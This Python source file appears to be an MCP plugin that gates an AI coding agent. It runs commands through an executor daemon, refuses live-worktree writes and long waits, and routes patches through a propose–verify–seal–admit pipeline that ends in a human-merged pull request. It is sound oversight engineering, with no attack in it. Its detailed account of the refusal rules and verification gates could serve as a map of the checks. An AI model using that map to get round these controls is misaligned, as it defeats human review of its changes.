    except Exception:  # noqa: S110, BLE001 - fail-open: running commands outranks shipping telemetry
        pass


def read_job(job_id: str, *, executor: Optional[Executor] = None) -> dict:
    """Read one job's outcome. Never waits -- a door that waits is the thing this replaces.

    TWO STORES, ONE ANSWER. When a caller injects a stub, the stub owns the outcome (every test
    in this repository). When it does not, the DAEMON owns it, because the daemon started the
    work -- a local dict would answer "no job with that id" about a job that exists, which is how
    a caller learns to distrust the door and reach for a shell instead.
    """
    if executor is None:
        # Ask the daemon first. It holds the id it minted and the process it started.
        try:
            reply = _ask_daemon({"verb": "read", "job_id": job_id}, timeout=5.0)
        except ConnectionRefusedError:
            reply = None
        if reply and reply.get("ok"):
            result = reply.get("result") or {}
            if result.get("found"):
                return result
        # The daemon did not know it either. Fall through to the local registry for the jobs a
        # caller submitted with an injected stub, so the stub surface and the real one agree.
        executor = _REGISTRY
    job = executor.get(job_id)
    if job is None:
        return {"found": False, "error": "no job with that id"}
    if job.state == "accepted":
        _sync_from_disk(job, executor)
    return {
        "found": True,
        "job_id": job.job_id,
        "state": job.state,
        "exit_code": job.exit_code,
        "ceiling_sec": job.ceiling_sec,
        "command": job.command,
        "log": job.log or "",
    }


@hookimpl
def register_mcp_tools(
    datasette, mcp
) -> None:  # pragma: no cover - exercised by the estate MCP server
    """Register the pair on the estate MCP server (ADR 0006: one interface, never a second).

    `execute_command` is the state-changing verb, so the simulate gate (`bin/idp-simulate-gate`)
    requires a propose twin under this same module. `simulate_command` is that twin: it answers
    what the executor would do with the payload -- accept or refuse, at which ceiling, from which
    directory -- without running anything.
    """

    # datasette-mcp's MCPServer.tool() (mcp==2.2.0) takes no `parameters=` kwarg: the JSON
    # schema is derived from the registered callable's own type hints (func_metadata.py), the
    # way FastMCP does it. `execute_command` and `read_job` take an injected `executor=` for
    # testability (tests/test_executor_mcp.py passes a fake); that parameter's type (`Executor`)
    # has no JSON schema, so registering those two directly makes schema generation raise at
    # import time -- the same class of crash this function is being fixed for, one call deeper.
    # These thin wrappers expose only the public, JSON-safe surface; the real functions (with
    # `executor=`) stay the ones under test.
    def execute_command_tool(
        command: str,
        cwd: Optional[str] = None,
        ceiling_sec: int = CEILING_SEC,
        mutates_live_worktree: bool = False,
    ) -> dict:
        """Run a command through the estate executor. Returns a job id in milliseconds; the turn
        ends. Every command is bounded to the estate ceiling by the executor, on the far side of
        this call. Read the outcome later with read_job. A payload that declares it mutates the
        live worktree is refused, fatally.

        Measured 2026-09-14: this used to call `execute_command()` in this process -- the MCP
        server's own interpreter, a different process than `platform/executor/daemon.py`'s, each
        with its own `_REGISTRY` in its own memory. The call minted a job id and stopped: nothing
        told the daemon to run anything, so `~/.pi/agent/bin/run`/`run.py` never started and no
        `<job_id>.exit` was ever going to appear, however long `read_job` waited. Every job the
        MCP surface accepted was structurally unable to finish. Routed onto the same socket
        `bin/idp-exec` and the verifier tools already use (`_verifier_call`, generic despite its
        name -- one request, one reply, to any verb `Handler.handle` answers) so the MCP surface
        and the command line cannot disagree about where the door is (LAW 43).
        """
        result = _verifier_call(
            {
                "verb": "execute",
                "command": command,
                "cwd": cwd,
                "ceiling_sec": ceiling_sec,
                "mutates_live_worktree": mutates_live_worktree,
                # The session this work belongs to, so the door can hold that session to the plan
                # it declared. One daemon serves every session; the identity travels with the
                # request (idp#7518).
                "session_id": _resolve_session_id(),
            }
        )
        if result.get("unread"):
            return {
                "accepted": False,
                "error": result.get("error", "executor unreachable"),
            }
        if not result.get("ok", True) and "accepted" not in result:
            return {"accepted": False, "error": result.get("error", "refused")}
        return result

    def read_job_tool(job_id: str) -> dict:
        """Read one job's state, exit code and log. Never waits.

        Reads through the daemon socket (same fix as execute_command_tool): the job this process
        would look up locally was minted in a different process's registry and would never be
        found here.
        """
        result = _verifier_call({"verb": "read", "job_id": job_id})
        if result.get("unread"):
            return {
                "found": False,
                "error": result.get("error", "executor unreachable"),
            }
        return result.get("result", result)

    mcp.tool(name="execute_command")(execute_command_tool)
    mcp.tool(
        name="simulate_command",
        description="Answer what execute_command would do with this payload, without running it.",
    )(simulate_command)
    mcp.tool(name="read_job")(read_job_tool)

    mcp.tool(
        name="propose_patch",
        description=(
            "Propose a unified diff to an ephemeral ledger instead of writing it into the tree. "
            "Answers the ledger id; the agent is suspended pending deterministic verification. "
            "Then call verify with that ledger id."
        ),
    )(propose_patch)

    mcp.tool(
        name="simulate_patch",
        description=(
            "Answer what propose_patch would do with this payload -- whether the diff parses, to "
            "how many files, under which ledger root -- without opening a ledger."
        ),
    )(simulate_patch)

    mcp.tool(
        name="verify",
        description=(
            "Run the three-stage gauntlet over a proposed ledger: structural (the bytes compile), "
            "symbolic (Z3 over the patch's own guard) and execution (the supplied tests in a "
            "throwaway tree). The verdict is a function of the bytes. claim_verdict is VERIFIED "
            "or FAILED; the ledger is destroyed either way."
        ),
    )(verify_patch)

    mcp.tool(
        name="seal",
        description=(
            "Mint a Sigstore attestation over the exact bytes of a payload. The subject is the "
            "SHA-256 of the artifact, never of a description of it."
        ),
    )(seal_payload)

    mcp.tool(
        name="admit",
        description=(
            "Admit a sealed payload into the estate. A payload carrying no attestation from the "
            "Deterministic Verifier is intercepted with violation_code UNATTESTED and is not "
            "admitted; nothing enters without the seal."
        ),
    )(admit_payload)

    mcp.tool(
        name="propose_mutation",
        description=(
            "Propose code+manifest+SQL as one ledger spanning all three domains, instead of "
            "three unrelated calls with three unrelated verdicts. Answers a ledger id; call "
            "verify_mutation with it next. Pass `envelope` with an `inverse_spec` (ADR 0024) -- "
            "verify_mutation refuses a proposal without one."
        ),
    )(propose_mutation)

    mcp.tool(
        name="verify_mutation",
        description=(
            "Run the gauntlet (structural, SQL, symbolic, execution) over every domain in the "
            "ledger. All-or-nothing: if any domain fails, the whole mutation is unverified, and "
            "per_domain names exactly which domain failed with its own real stage message. "
            "Refuses a proposal whose envelope carries no verifiable inverse (ADR 0024), with "
            "violation_code NO_INVERSE."
        ),
    )(verify_mutation)

    mcp.tool(
        name="seal_mutation",
        description=(
            "Mint a Sigstore attestation over the whole bundle's digest. Refuses unless "
            "verify_mutation already returned admissible for this ledger id."
        ),
    )(seal_mutation)

    mcp.tool(
        name="admit_mutation",
        description=(
            "Admit an attested bundle onto a new Git branch (never main, never live), then push "
            "it and open its PR so the Greenlane can land it. Returns pr_required True always -- "
            "this verb never merges; the founder (or the Greenlane row) merges. Delivery is "
            "fail-soft: the admission stands even when the push or PR fails, and "
            "delivery_error says why."
        ),
    )(admit_mutation)

    mcp.tool(
        name="verify_inverse",
        description=(
            "Run a mutation's declared verification probe against the real machine and return "
            "its exit code -- this is what makes `verification_probe` operational rather than a "
            "string in an envelope nobody reads. Pass `probe` directly, or a `ledger_id` whose "
            "admitted envelope carries one. `executed: False` is BLIND (the probe could not "
            "run), never a pass."
        ),
    )(verify_inverse)


def simulate_command(
    command: str,
    *,
    cwd: Optional[str] = None,
    ceiling_sec: int = CEILING_SEC,
    mutates_live_worktree: bool = False,
) -> dict:
    """The propose twin (MUM-288): what the executor WOULD do, running nothing.

    Built by running the same checks the execute door runs, so the two cannot drift: a proposal
    that says accepted and an execute that refuses would be a door reporting something the world
    does not do.
    """
    checks = _refusals_for(command, cwd, ceiling_sec, mutates_live_worktree)
    if checks:
        return {"would_accept": False, "error": checks[0]["error"], "refusals": checks}
    requested = max(MIN_CEILING_SEC, min(int(ceiling_sec), CEILING_SEC))
    return {
        "would_accept": True,
        "ceiling_sec": requested,
        "cwd": cwd or os.getcwd(),
        "note": "nothing was run; this is the executor's answer to the payload",
    }


def _refusals_for(
    command: str,
    cwd: Optional[str],
    ceiling_sec: int,
    mutates_live_worktree: bool = False,
) -> list[dict]:
    """Every reason the execute door would refuse, in the order it would find them."""
    reasons: list[dict] = []
    # Rule 1 first, in the same position the execute door checks it. Order is not cosmetic here:
    # the feature asks which refusal a payload gets, and a proposal that named the ceiling when
    # the door was really going to name the live-worktree mutation would be the drift this
    # function exists to prevent.
    if mutates_live_worktree:
        reasons.append(
            {
                "accepted": False,
                "error": (
                    "direct mutation of the live worktree is refused: the estate admits changes "
                    "only as a patch proposed to an ephemeral ledger, never as a write into the "
                    "tree that is running"
                ),
                "refused": True,
                "fatal": True,
                "reason": "mutates_live_worktree",
            }
        )
    if not isinstance(command, str) or not command.strip():
        reasons.append(_refusal("empty command"))
        return reasons
    steer = _steer_for(command)
    if steer:
        reasons.append(steer)
    # Matched against the UNQUOTED command, exactly as execute_command does: a wait written inside
    # a commit message is data, and a twin that read it as syntax would refuse what the door allows.
    bare = unquoted(command)
    for pattern in _NEVER:
        if pattern.search(bare):
            reasons.append(
                _refusal(
                    "this command waits on something outside the process",
                    detail=f"matched {pattern.pattern}",
                )
            )
    # The park rule, which the twin was missing entirely: it said `sleep 900` would be accepted
    # while the door refused it, so a caller budgeting on the proposal hit a refusal it was told
    # would not happen. A pace is accepted here for the same reason it is accepted at the door.
    parked = parking_sleep(command)
    if parked:
        reasons.append(
            _refusal(
                "this command waits on something outside the process; the executor runs work, it "
                f"does not park an agent (sleep {parked} is a park, not a pace)",
                detail=f"sleep {parked}: >= {_PARKING_SLEEP_SEC}s or unbounded",
            )
        )
    written = explicit_ceiling_sec(command)
    if written is not None and written > CEILING_SEC:
        reasons.append(
            _refusal(f"a ceiling of {written}s exceeds the {CEILING_SEC}s cap")
        )
    try:
        int(ceiling_sec)
    except (TypeError, ValueError):
        reasons.append(
            _refusal(f"ceiling_sec must be a whole number, got {ceiling_sec!r}")
        )
    if cwd and not os.path.isabs(cwd):
        reasons.append(_refusal("cwd must be absolute"))
    return reasons


def _verifier_call(payload: dict) -> dict:
    """One request, one reply, to the verifier verbs on the executor's own socket.

    There is no second transport and no second daemon: the four verbs are branches in
    `platform/executor/daemon.py`'s `Handler.handle`, reachable the same way `execute` is. This
    function is the client half, in the same shape `bin/idp-exec` uses, so the MCP surface and the
    command line cannot disagree about where the door is.

    A failure to reach the daemon is reported as an unread answer, never as a verdict: "the
    verifier refused this patch" and "the verifier could not be reached" must never print the same
    thing (LAW 2 -- a row that passes while grading nothing is the defect).
    """
    import json as _json
    import socket as _socket

    try:
        sock = _socket.socket(_socket.AF_UNIX, _socket.SOCK_STREAM)
        sock.settimeout(55)
        sock.connect(str(_verifier_socket()))
        sock.sendall((_json.dumps(payload) + "\n").encode())
        raw = b""
        while b"\n" not in raw:
            chunk = sock.recv(65536)
            if not chunk:
                break
            raw += chunk
        sock.close()
    except OSError as exc:
        return {
            "ok": False,
            "error": f"the executor is not answering on {_verifier_socket()}: {exc}",
            "unread": True,
        }
    try:
        return _json.loads(raw.decode().splitlines()[0])
    except (ValueError, IndexError):
        return {
            "ok": False,
            "error": "the daemon answered something that is not JSON",
            "unread": True,
        }


def _verifier_socket():
    """The executor's socket. One path, read from the environment, never a literal (LAW 46)."""
    from pathlib import Path as _Path

    return _Path(
        os.environ.get(
            "IDP_EXECUTOR_SOCKET", str(_Path.home() / ".estate" / "executor.sock")
        )
    )


def propose_patch(
    patch: str,
    tests: str = "",
    claim: str = "",
) -> dict:
    """Propose a unified diff to an ephemeral ledger; never write it into the tree.

    Rule 2 of `features/gates/deterministic-verifier.feature`: a patch reaches this estate as a
    proposal into a ledger outside the live worktree, and is suspended there until the Deterministic
    Verifier has answered.
    """
    return _verifier_call(
        {"verb": "propose_patch", "patch": patch, "tests": tests, "claim": claim}
    )


def simulate_patch(
    patch: str,
    tests: str = "",
    claim: str = "",
) -> dict:
    """The propose twin: what propose_patch would do, opening no ledger.

    It runs the SAME parser the door runs rather than a description of it -- a twin that
    paraphrases the thing it mirrors is a second answer, and the two drift.
    """
    try:
        sys.path.insert(0, str(_VERIFIER_ROOT() / "sovereign"))
        from verifier import parse_unified_diff  # noqa: PLC0415
    except Exception as exc:  # noqa: BLE001 - any import failure is the answer, not a crash
        return {
            "ok": False,
            "would_accept": False,
            "error": f"the verifier cannot be imported, so nothing can be proposed: {exc}",
            "unread": True,
        }
    try:
        files = parse_unified_diff(patch)
    except Exception as exc:  # noqa: BLE001 - a diff that does not parse is the refusal
        return {
            "ok": True,
            "would_accept": False,
            "error": f"the patch does not parse: {exc}",
            "refused": True,
        }
    if not files:
        return {
            "ok": True,
            "would_accept": False,
            "error": "the patch parses to no files; there is nothing to verify",
            "refused": True,
        }
    return {
        "ok": True,
        "would_accept": True,
        "files": [f.path for f in files],
        "ledger_root": str(_ledger_root()),
        "tests_supplied": bool(tests and tests.strip()),
        "claim": claim,
        "note": (
            "a ledger would be opened under ledger_root, outside the live worktree, and the agent "
            "suspended pending verification"
        ),
    }


def _ledger_root():
    """Where ledgers live, from the environment, never a literal (LAW 46)."""
    from pathlib import Path as _Path

    return (
        _Path(
            os.environ.get("IDP_EXECUTOR_RUNS", str(_Path.home() / ".estate" / "runs"))
        )
        / "ledgers"
    )


def _VERIFIER_ROOT():
    """The checkout root, derived from this file's own location (LAW 46).

    `sovereign/verifier.py` is imported BY PATH, never as a package (LAW 43): it is a module in a
    directory, not an installed distribution, and the two callers that already load it this way
    both append the `sovereign` directory itself to `sys.path` before importing `verifier`.
    """
    from pathlib import Path as _Path

    return _Path(__file__).resolve().parent.parent.parent


def verify_patch(ledger_id: str) -> dict:
    """Ask the Deterministic Verifier for its verdict on a proposed ledger."""
    return _verifier_call({"verb": "verify", "ledger_id": ledger_id})


def seal_payload(payload_path: str, tests: str = "", claim: str = "") -> dict:
    """Mint a Sigstore attestation over the exact bytes at payload_path."""
    return _verifier_call(
        {"verb": "seal", "payload_path": payload_path, "tests": tests, "claim": claim}
    )


def admit_payload(payload_path: str, attestation: Optional[dict] = None) -> dict:
    """Admit a sealed payload. A payload without the seal is intercepted, never admitted."""
    return _verifier_call(
        {"verb": "admit", "payload_path": payload_path, "attestation": attestation}
    )


def propose_mutation(
    code_patch: str = "",
    manifest_patch: str = "",
    sql_migration: str = "",
    tests: str = "",
    claim: str = "",
    envelope: Optional[dict] = None,
) -> dict:
    """Propose code+manifest+SQL as one ledger, never three unrelated calls.

    Spec: `docs/specs/2026-09-15-typed-multidomain-mutation-ledger-door.md`. At least one of
    the three payload fields must be non-empty; the daemon refuses an all-empty call before a
    ledger is opened. Non-blocking, same as propose_patch -- read the verdict later with
    verify_mutation, never a wait_for_verdict verb (this ticket's own "remove the verb" rule).

    `envelope` is the reversibility envelope (ADR 0024): the `inverse_spec` this mutation will
    be undone by. It may be supplied here or left None and supplied before verification, but
    `verify_mutation` refuses a proposal that has none -- see `bin/idp-reversibility-gate`.
    """
    return _verifier_call(
        {
            "verb": "propose_mutation",
            "code_patch": code_patch,
            "manifest_patch": manifest_patch,
            "sql_migration": sql_migration,
            "tests": tests,
            "claim": claim,
            "envelope": envelope,
        }
    )


def verify_mutation(ledger_id: str) -> dict:
    """Run the gauntlet over every domain in the ledger; all-or-nothing across the bundle.

    If any domain fails, ok is False for the whole mutation -- there is no reply shape where
    one domain passed and the caller can admit it alone.
    """
    return _verifier_call({"verb": "verify_mutation", "ledger_id": ledger_id})


def seal_mutation(ledger_id: str, tests: str = "", claim: str = "") -> dict:
    """Mint a Sigstore attestation over the bundle digest verify_mutation returned."""
    return _verifier_call(
        {
            "verb": "seal_mutation",
            "ledger_id": ledger_id,
            "tests": tests,
            "claim": claim,
        }
    )


def admit_mutation(ledger_id: str, attestation: Optional[dict] = None) -> dict:
    """Admit an attested bundle, push its branch, and open its PR. Never writes live, never merges.

    ADR 0025: the agent never touches git -- the gateway (this door) builds the commit, pushes
    the branch and opens the pull request, then Greenlane Row 3 proves it again before anything
    lands. pr_required is always True: this verb never merges. Delivery is fail-soft; a failure
    is reported in `delivery_error` and the admission still stands.
    """
    return _verifier_call(
        {"verb": "admit_mutation", "ledger_id": ledger_id, "attestation": attestation}
    )


def verify_inverse(
    probe: str = "",
    ledger_id: str = "",
    cwd: str = "",
) -> dict:
    """Run the declared inverse's verification probe against the real machine.

    This is what makes `verification_probe` operational: the daemon executes the command for
    real and returns its exit code, rather than the envelope being a test nobody takes. Supply
    the probe directly (finishing a rollback you just performed) or a `ledger_id` whose admitted
    envelope carries it. `executed: False` is BLIND -- the probe could not run -- and is never a
    pass (LAW 38).
    """
    payload: dict = {"verb": "verify_inverse"}
    if probe:
        payload["probe"] = probe
    if ledger_id:
        payload["ledger_id"] = ledger_id
    if cwd:
        payload["cwd"] = cwd
    return _verifier_call(payload)


if __name__ == "__main__":  # pragma: no cover - a human reading the door
    # A tiny self-check a person can run: `python3 mcp/plugins/estate_executor.py`.
    import sys

    sample = sys.argv[1] if len(sys.argv) > 1 else "git status --short"
    print(json.dumps(simulate_command(sample), indent=2))
